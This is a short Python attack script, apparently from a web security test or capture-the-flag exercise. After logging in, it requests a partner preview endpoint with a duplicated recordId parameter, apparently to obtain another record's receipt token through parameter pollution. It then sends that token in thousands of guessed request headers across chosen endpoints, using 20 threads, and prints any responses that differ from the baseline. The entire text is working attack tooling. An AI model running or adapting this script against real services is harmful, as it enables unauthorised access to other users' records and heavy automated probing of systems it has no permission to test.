import requests,sys,json,concurrent.futures as cf
from lib import B,login
s=requests.Session();login(s)
s.mount('http://',requests.adapters.HTTPAdapter(pool_maxsize=30))
rec=s.get(B+'/api/partners/atlas/preview?recordId=rec-104&recordId=rec-eclipse-772').json()['receipt']
eps=sys.argv[1:]
words=list(dict.fromkeys(w.strip() for w in open('params.txt',encoding='latin1') if w.strip() and w.strip().replace('-','').replace('_','').isalnum()))
words=words+['X-'+w for w in words[:1500]]
refs={e:s.get(B+e).text for e in eps}
def f(a):
    e,w=a
    for i in range(3):
        try: r=s.get(B+e,headers={w:rec},timeout=15); break
        except Exception: r=None
    if r is None: return ('ERR',e,w)
    if r.text!=refs[e]: return (e,w,r.status_code,r.text[:300])
with cf.ThreadPoolExecutor(20) as ex:
    for x in ex.map(f,[(e,w) for e in eps for w in words]):
        if x: print(x,flush=True)
print('done')
